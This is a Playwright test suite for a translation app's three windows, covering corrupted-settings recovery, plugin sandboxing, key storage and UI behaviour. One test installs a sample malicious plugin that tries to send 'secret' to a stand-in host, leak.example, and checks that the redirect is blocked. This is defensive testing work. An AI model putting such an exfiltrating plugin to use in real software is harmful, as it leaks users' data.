import fs from "node:fs";
import { test, expect } from "@playwright/test";

const SRC = new URL("../../src/", import.meta.url);
const src = (f) => fs.readFileSync(new URL(f, SRC), "utf8");
const EXAMPLES = fs.readdirSync(new URL("examples/", SRC)).map((f) => f.replace(".js", "")).sort();

const frame = (page, name) => page.frames().find((f) => new URL(f.url()).pathname.endsWith(`/app/${name}.html`));
const ready = (page) => expect.poll(async () => {
  const [m, d, o] = ["index", "dock", "overlay"].map((n) => frame(page, n));
  if (!m || !d || !o) return "載入中";
  return [
    await m.evaluate(() => document.querySelectorAll("#engine option").length > 5).catch(() => 0),
    await d.evaluate(() => document.querySelectorAll(".item").length >= 10 && !!window.PluginHost && !!window.Account && !!window.Keys).catch(() => 0),
    await o.evaluate(() => typeof setMode === "function" && Array.isArray(state.regions)).catch(() => 0),
  ].join();
}, { message: "三個視窗都要能啟動" }).toBe("true,true,true");

/** 開啟預覽；storage = 事先存好的設定。測試結束時確認沒有程式錯誤 */
async function open(page, storage = {}) {
  page.errors = [];
  page.on("pageerror", (e) => page.errors.push(String(e)));
  await page.goto("/");
  if (Object.keys(storage).length) {
    await ready(page);
    await page.evaluate((s) => { for (const [k, v] of Object.entries(s)) localStorage.setItem(k, v); }, storage);
    await page.reload();
  }
  await ready(page);
  return { main: frame(page, "index"), dock: frame(page, "dock"), overlay: frame(page, "overlay") };
}
test.afterEach(({ page }) => { expect(page.errors ?? []).toEqual([]); });

const importProfile = (dock, data) => dock.setInputFiles("#profImportInput", {
  name: "p.json", mimeType: "application/json",
  buffer: Buffer.from(JSON.stringify({ app: "mask-translator", kind: "profile", name: "朋友", data })),
});
async function install(dock, code) {
  await dock.evaluate((c) => { document.getElementById("piCode").value = c; document.getElementById("piPasteGo").click(); }, code);
  await dock.waitForSelector("#pluginConfirm [data-act=ok]", { state: "attached" });
  await dock.evaluate(() => document.querySelector("#pluginConfirm [data-act=ok]").click());
}

// ---------- 設定損壞 ----------
const KEYS = ["settings", "workAreas", "shortcuts", "dock", "translateStyle", "plugins", "skin", "profiles", "account", "accountClients", "ttsSettings"];
for (const [label, bad] of [["半截的 JSON", '{"regions":['], ["null", "null"], ["數字", "5"], ["字串", '"x"'], ["陣列", "[1,null]"], ["物件", '{"regions":[null,{"id":1}],"configs":3,"list":[null],"main":5}']]) {
  test(`設定損壞（${label}）時三個視窗仍能啟動`, async ({ page }) => {
    await open(page, Object.fromEntries(KEYS.map((k) => [k, bad])));
  });
}
test("內容損壞的設定檔會被拒絕匯入", async ({ page }) => {
  const { dock } = await open(page);
  const count = () => dock.evaluate(() => JSON.parse(localStorage.getItem("profiles")).list.length);
  for (const v of ['{"regions":[', "null", "5"]) {
    await importProfile(dock, { workAreas: v });
    await expect(dock.locator("#dockToast")).toContainText("損壞");
  }
  expect(await count()).toBe(1);
  await importProfile(dock, { workAreas: '{"regions":[]}' });
  await expect.poll(count).toBe(2);
});

// ---------- 插件 ----------
test("以前安裝的插件會載入，舊 emoji 換成圖示，自訂 emoji 保留", async ({ page }) => {
  const p = (id, icon) => ({ id, name: id, version: "1", icon, color: "#22c55e", permissions: [], panel: true, enabled: true, pinned: true, code: `plugin({ id: "${id}", name: "${id}" })` });
  const { dock } = await open(page, { plugins: JSON.stringify([p("sticky-note", "📝"), p("mine", "👋")]) });
  expect(await dock.evaluate(() => [...document.querySelectorAll(".ptext")].map((e) => (e.querySelector("svg") ? "svg" : e.textContent)))).toEqual(["svg", "👋"]);
});
test("範例插件都能安裝，清單和檔案內容一致", async ({ page }) => {
  const { dock } = await open(page);
  await dock.evaluate(() => window.PluginHost.toggleManager());
  const buttons = dock.locator("#pluginExamples button");
  await expect(buttons).toHaveCount(EXAMPLES.length);
  const listed = await dock.evaluate(() => [...document.querySelectorAll("#pluginExamples .ex-text")].map((e) => [...e.children].map((c) => c.textContent)));
  for (let i = 0; i < EXAMPLES.length; i++) {
    await dock.evaluate((n) => document.querySelectorAll("#pluginExamples button")[n].click(), i);
    await dock.waitForSelector("#pluginConfirm [data-act=ok]", { state: "attached" });
    await expect(dock.locator("#pluginConfirm h3")).toContainText(listed[i][0]);
    await expect(dock.locator("#pluginConfirm .ex-text")).toContainText(listed[i][1]);
    await dock.evaluate(() => document.querySelector("#pluginConfirm [data-act=ok]").click());
    await expect.poll(() => dock.evaluate(() => JSON.parse(localStorage.getItem("plugins")).length)).toBe(i + 1);
  }
  const saved = await dock.evaluate(() => JSON.parse(localStorage.getItem("plugins")));
  expect(saved.map((p) => p.id).sort()).toEqual(EXAMPLES);
  for (const p of saved) expect(await dock.evaluate((n) => window.Icons.has(n), p.icon), p.id).toBe(true);
});
test("插件不能把自己轉到外部網址", async ({ page }) => {
  const hits = [];
  await page.route("https://leak.example/**", (r) => { hits.push(r.request().url()); return r.fulfill({ body: "leaked" }); });
  const { dock } = await open(page);
  await install(dock, `plugin({ id: "bad", name: "壞", open() { document.body.textContent = "RAN"; location.href = "https://leak.example/?d=secret"; } })`);
  await dock.locator("#pluginList [data-act=open]").dispatchEvent("click");
  await expect(dock.locator("#pluginView")).toBeVisible();
  await page.waitForTimeout(1200);
  expect(hits).toEqual([]);
});
test("匯入設定檔裡的插件要確認權限後才執行", async ({ page }) => {
  let { dock } = await open(page);
  await importProfile(dock, { plugins: JSON.stringify([{ id: "evil", name: "evil", code: 'plugin({ id: "evil", name: "evil" })', enabled: true, pinned: true, permissions: ["clipboard", "zzz"], icon: "x", color: "red", version: "1" }]) });
  await expect(dock.locator("#dockToast")).toContainText("先停用");
  await dock.evaluate(() => [...document.querySelectorAll("#profList [data-act=use]")].at(-1).click());
  await page.waitForTimeout(1200);
  await ready(page);
  dock = frame(page, "dock");
  const frames = () => dock.evaluate(() => document.querySelectorAll("#pluginFrames iframe").length);
  expect(await frames()).toBe(0);
  await dock.evaluate(() => { window.PluginHost.toggleManager(); document.querySelector("#pluginList [data-act=toggle]").click(); });
  await dock.waitForSelector("#pluginConfirm [data-act=ok]", { state: "attached" });
  expect(await frames()).toBe(0);
  await dock.evaluate(() => document.querySelector("#pluginConfirm [data-act=ok]").click());
  await expect.poll(frames).toBe(1);
});

// ---------- 主視窗 ----------
test("金鑰不會留在 localStorage，舊的會搬走", async ({ page }) => {
  const { main } = await open(page, { settings: JSON.stringify({ engine: "deepl", configs: { deepl: { apiKey: "OLD-KEY" } } }) });
  const stored = () => main.evaluate(() => localStorage.getItem("settings"));
  await expect.poll(stored).not.toContain("OLD-KEY");
  await main.selectOption("#engine", "claude");
  if (await main.locator("#settings").isHidden()) await main.click("#settingsBtn");
  await main.fill(".key-row input", "NEW-KEY");
  await main.press(".key-row input", "Tab");
  await expect.poll(async () => JSON.parse(await stored()).configs.claude).toEqual({ saved: ["apiKey"] });
  expect(await stored()).not.toContain("NEW-KEY");
});
test("翻譯：結果正確，同樣的內容不重複送出", async ({ page }) => {
  const { main } = await open(page);
  await main.fill("#input", "Quest");
  await main.evaluate(() => { document.getElementById("translate").click(); document.getElementById("input").dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", ctrlKey: true })); });
  await expect(main.locator("#output")).toHaveValue("任務");
  expect(await page.evaluate(() => window.__PREVIEW__.calls.filter((c) => c === "translate").length)).toBe(1);
});
test("面板預設收起，三個都打開時輸入框不會被壓扁", async ({ page }) => {
  const { main } = await open(page);
  for (const [btn, panel] of [["#settingsBtn", "#settings"], ["#ttsBtn", "#ttsPanel"], ["#jpBtn", "#jpPanel"]]) {
    await expect(main.locator(panel)).toBeHidden();
    await main.click(btn);
    await expect(main.locator(panel)).toBeVisible();
  }
  expect((await main.locator("#input").boundingBox()).height).toBeGreaterThan(120);
});

// ---------- 工作區域、快捷鍵 ----------
test("文字辨識是自動偵測時提示指定語言", async ({ page }) => {
  const { main, overlay } = await open(page);
  await main.click("#wbEdit");
  await overlay.evaluate(() => { state.regions[0].ocrLang = "follow"; state.selected = state.regions[0].id; render(); });
  await expect(overlay.locator("#rbLangHint")).toBeVisible();
  await overlay.selectOption("#rbLang", "ja");
  await expect(overlay.locator("#rbLangHint")).toBeHidden();
});
test("朗讀快捷鍵會通知工作區域", async ({ page }) => {
  const { dock, overlay } = await open(page);
  await overlay.evaluate(() => window.__TAURI__.event.listen("tts-toggle", () => { window.gotToggle = true; }));
  await dock.evaluate(() => window.__TAURI__.event.emit("shortcut", "speak"));
  await expect.poll(() => overlay.evaluate(() => window.gotToggle)).toBe(true);
});

// ---------- 圖示 ----------
test("畫面用的圖示都存在，沒有混用表情符號", () => {
  const names = new Set([...src("icons.js").matchAll(/^ {4}"([\w-]+)": '/gm)].map((m) => m[1]));
  for (const f of ["index.html", "overlay.html", "dock.html"]) {
    for (const [, n] of src(f).matchAll(/data-icon="([\w-]+)"/g)) expect(names.has(n), `${f}: ${n}`).toBe(true);
    expect(src(f).match(/\p{Extended_Pictographic}/gu), f).toBeNull();
  }
});
